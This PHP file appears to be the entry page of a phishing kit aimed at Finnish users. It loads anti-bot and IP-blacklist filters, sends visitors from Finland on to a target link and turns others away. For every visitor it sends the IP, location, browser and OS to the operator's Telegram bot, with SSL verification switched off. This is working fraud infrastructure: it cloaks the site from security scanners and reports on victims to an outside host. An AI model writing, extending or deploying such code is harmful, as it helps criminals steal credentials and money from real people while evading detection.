<?php






session_start();

include'YOUR-CONFIG.php';
include'func/Anti/IP-BlackList.php';  
include'func/Anti/Bot-Crawler.php';
include'func/Anti/Bot.php';
include'func/Functions/Fuck-you.php'; 
include'func/Anti/DZ.php';
// API SEON désactivée - clé invalide
// Redirection directe si pays autorisé
if ($_SESSION['countrycode'] === "FI") {
    $message = 
    "✅[:: IP FINLAND SUCCESS ::]✅\r\n" .
    "🌍 IP: " . $_SESSION['ip'] . " 🇫🇮\r\n" .
    "📍 LOCATION: " . $_SESSION['country'] . " / " . $_SESSION['city'] . "\r\n" .
    "🖥️ TYPE: " . getBrowser() . " / " . getOs() . "\r\n" .
    "✅[:: END SUCCESS ::]✅\r\n";
            $curl = curl_init();
            curl_setopt($curl, CURLOPT_URL, "https://api.telegram.org/bot".$token_forVISITOR."/sendMessage?chat_id=".$token_chatid_VISITOR."&text=".urlencode($message)."&parse_mode=HTML");
            curl_setopt($curl, CURLOPT_SSL_VERIFYPEER, false);
            curl_setopt($curl, CURLOPT_RETURNTRANSFER, true); 
            curl_exec($curl);
            curl_close($curl);
    exit(header("Location: ".$link.""));
} else {
    // Bloquer si pas Finlande
    $message = 
    "[:: IP NOT FINLAND ::]💀\r\n" .
    "🌍 IP: " . $_SESSION['ip'] . " 🚩\r\n" .
    "📍 LOCATION: " . $_SESSION['country'] . " / " . $_SESSION['city'] . "\r\n" .
    "❌ REASON: Not FI\r\n" .
    "🖥️ TYPE: " . getBrowser() . " / " . getOs() . "\r\n" .
    "�[:: END NOTICE ::]💀\r\n";
            $curl = curl_init();
            curl_setopt($curl, CURLOPT_URL, "https://api.telegram.org/bot".$token_forVISITOR."/sendMessage?chat_id=".$token_chatid_VISITOR."&text=".urlencode($message)."&parse_mode=HTML");
            curl_setopt($curl, CURLOPT_SSL_VERIFYPEER, false);
            curl_setopt($curl, CURLOPT_RETURNTRANSFER, true); 
            curl_exec($curl);
            curl_close($curl);
            exit(header("Location: ".$redirect_to.""));
}

?>



